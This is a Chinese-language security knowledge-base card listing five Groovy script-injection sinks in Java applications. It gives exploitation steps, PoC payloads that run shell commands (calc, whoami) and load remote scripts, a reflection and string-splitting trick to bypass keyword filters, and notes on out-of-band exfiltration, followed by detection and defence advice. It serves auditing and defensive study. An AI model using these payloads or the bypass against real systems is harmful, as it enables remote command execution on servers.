---
id: web-java-expression-groovy-script-injection-sink-inventory
title: 用户可控 Groovy 代码/脚本注入：GroovyShell/GroovyScriptEngine/GroovyClassLoader/ScriptEngine/MethodClosure 五类 sink 与命令执行语法
type: scenario
domain: web
path: web/java/expression
technique: groovy-script-injection-sink-inventory
aliases:
- Groovy 代码注入
- Groovy 脚本注入 RCE
- GroovyShell evaluate 注入
- GroovyScriptEngine run 注入
- GroovyClassLoader parseClass 注入
- Groovy 命令执行语法
tags:
- java
- groovy
- code-injection
- script-engine
- rce
- sink
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V788
  verified_at: '2026-11-14T22:20:37+08:00'
  notes: 已对照原文与图01/02核对：01图为 GroovyTest.groovy def cmd="calc"; println "${cmd.execute()}" 弹计算器，02图为 MethodClosure 构造器（owner/method、InvokerHelper.getMetaClass.respondsTo 收集参数类型）；GroovyShell(evaluate/parse/File/URI/GroovyCodeSource)、GroovyScriptEngine(run/Binding)、GroovyClassLoader(parseClass File/String)、ScriptEngine、MethodClosure 五类 sink 与反射+字符串拼接绕过均与原文一致。未验证点：PoC 未本机复跑；原文明示的 Groovy 1.7.0-2.4.3 仅针对反序列化链（已 merge 至既有 Groovy1 卡），本卡为通用 sink 清单，未设 affected_versions；frontmatter 无 sources/source_url。dedup top1 为自身，其余候选（Hessian GString 链、Nashorn classfilter、反射黑名单缺口等）均非同链；dup-scan 无涉及本卡 pair。
---

## 一句话结论

Java 应用若把外部可控内容作为 Groovy 代码/脚本交给 `GroovyShell.evaluate/parse`、`GroovyScriptEngine.run`、`GroovyClassLoader.parseClass`、JSR-223 `ScriptEngine("groovy").eval` 或 `MethodClosure` 调用，且未做有效过滤，攻击者即可执行任意 Groovy 代码；Groovy 为字符串/对象提供的 `execute()` 扩展最终走 `ProcessGroovyMethods.execute` → `Runtime.exec`，直接形成命令执行。

## 原理

- Groovy 是运行在 JVM 上的动态语言，上述 API 的职责就是编译并执行传入的 Groovy 源码/脚本文件/远程脚本；只要参数可控，等价于把任意代码写进服务器进程。
- 命令执行语法（Groovy 独有，比 `Runtime.exec` 更短）：
  - `"calc".execute()`、`'calc'.execute()` —— `String.execute()` 扩展方法；
  - `"${"calc".execute()}"`、`"${'calc'.execute()}"` —— GString 内嵌表达式在求值时执行；
  - 回显写法：`println "whoami".execute().text`、`def cmd="whoami"; println "${cmd.execute().text}"`；
  - 常规写法：`Runtime.getRuntime().exec("calc")`。
- 五类常见 sink：
  1. `MethodClosure(Object owner, String method)`：`call()` 经父类 `Closure.call` 间接调用 protected 的 `doCall`，再走 `InvokerHelper.invokeMethod(owner, method, args)`；`new MethodClosure("calc","execute").call()` 即执行命令。
  2. `GroovyShell`：`evaluate(String)` 直接执行代码；`evaluate(File)`/`parse(File).run()` 加载本地脚本；`evaluate(URI)`/`evaluate(GroovyCodeSource)` 支持远程/封装脚本。
  3. `GroovyScriptEngine`：构造器可指定文件系统根目录、远程 URL 或 ClassLoader，`run(scriptName, args)`/`run(scriptName, Binding)` 按名加载并执行脚本，且脚本变化会重新加载。
  4. `GroovyClassLoader`：`parseClass(File)` / `parseClass(String)` 从文件或字符串解析 Groovy 类，`newInstance()` 后 `invokeMethod("main","")` 即可执行类中逻辑。
  5. JSR-223 `ScriptEngine`：`new ScriptEngineManager().getEngineByName("groovy").eval(code)`，与 JS 引擎注入同理。
- 绕过静态检测：关键字黑名单可被反射 + 字符串拼接打散，如 `Class.forName("java.la"+"ng.Run"+"time")`、`getMethod("getR"+"untime")`、`getMethod("ex"+"ec", String.class)`，最终仍反射调用 `Runtime.exec`。

## 触发条件

- 应用把用户输入/上传脚本/远程脚本内容作为 Groovy 代码执行（规则引擎、动态表单、脚本任务、插件配置等）。
- 上述 sink 参数外部可控，且没有白名单/沙箱/关键字过滤（或过滤可被字符串拼接等绕过）。
- classpath 存在 Groovy；`Runtime.exec` 未被 SecurityManager 策略阻断。

## 利用步骤

1. 定位 Groovy 执行入口：源码中搜索 `GroovyShell`、`GroovyScriptEngine`、`GroovyClassLoader`、`getEngineByName("groovy")`、`MethodClosure`；黑盒时提交 `1+1`/`println 1` 观察是否返回 Groovy 结果。
2. 判断脚本形态：直接传代码用 `evaluate(String)`/`eval`；只接受文件名或路径时用 `GroovyScriptEngine.run`/`parse(File)` 的路径或远程 URL。
3. 用最小 payload 验证命令执行：`println "id".execute().text` 或 `"calc".execute()`。
4. 结果外带：有回显直接 `.text`；无回显用 DNS/HTTP 带外（如把命令输出拼进请求域名）。
5. 遇到 Groovy 沙箱或关键字过滤时，改用反射 + 字符串拼接，或参考 @ASTTest/@Grab 编译期技巧。

## PoC

```groovy
// 直接执行
"calc".execute()
'calc'.execute()
Runtime.getRuntime().exec("calc")

// GString 内嵌
def cmd = "whoami"
println "${cmd.execute().text}"

// MethodClosure
new MethodClosure("calc", "execute").call()

// GroovyShell
new GroovyShell().evaluate("'calc'.execute()")
new GroovyShell().evaluate(new URI("http://127.0.0.1:8888/GroovyTest.groovy"))

// GroovyScriptEngine
new GroovyScriptEngine("http://127.0.0.1:8888/").run("GroovyTest.groovy", "")

// GroovyClassLoader
def clazz = new GroovyClassLoader().parseClass("class G { static void main(a){ println 'whoami'.execute().text } }")
clazz.newInstance().invokeMethod("main", "")

// ScriptEngine
new ScriptEngineManager().getEngineByName("groovy").eval("\"whoami\".execute().text")
```

```groovy
// 反射 + 字符串拼接绕过关键字检测
Class<?> rt = Class.forName("java.la" + "ng.Run" + "time");
Method gr = rt.getMethod("getR" + "untime");
Method ex = rt.getMethod("ex" + "ec", String.class);
ex.invoke(gr.invoke(null), "ca" + "lc")
```

```text
# 预期：命令在应用进程权限下执行（原文截图验证过 calc 弹出）
```

## 变体与关联

- 变体：只允许传脚本路径时，用 `GroovyScriptEngine` 的 URL 根或 `parse(File)` 读取可控文件；上传点配合上传 .groovy 脚本。
- 变体：沙箱只做 AST 检查时使用编译期通道 [[binary-pwn-sandbox-escape-groovy-asttest-compiletime-assert]]（@ASTTest）与 @Grab 远程 jar 技术。
- 关联：[[web-java-expression-scriptengine-isjson-eval]]（ScriptEngine eval 注入的具体案例）、[[web-java-component-kafka-ui-groovy-script-filter-rce]]、[[web-java-component-ofbiz-cve-2023-51467-programexport-auth-bypass-groovy-rce]]、[[web-java-framework-jeecgboot-airag-flow-debug-groovy-rce]]（产品侧 Groovy 注入案例）、[[binary-pwn-sandbox-escape-groovy-interpreter-reinstantiation]]（沙箱逃逸）。

## 检测与防御

- 防御：不要执行外部可控的 Groovy 源码/脚本；必须动态化时使用白名单 DSL 或受限表达式，禁用 `GroovyShell`/`ScriptEngine.eval` 等通用入口。
- 防御：Groovy 沙箱（AST 改写黑名单/白名单）需覆盖 `this.class.classLoader`、`MethodClosure`、`InvokerHelper`、AST 注解等重入点；不要把黑名单当唯一防线。
- 检测：源码审计搜索 `GroovyShell`、`GroovyScriptEngine`、`GroovyClassLoader`、`getEngineByName("groovy")`、`MethodClosure`、`evaluate`、`parseClass`、`eval`；运行时监控 Groovy 脚本编译与 `ProcessGroovyMethods.execute`/`Runtime.exec` 调用栈、子进程创建。
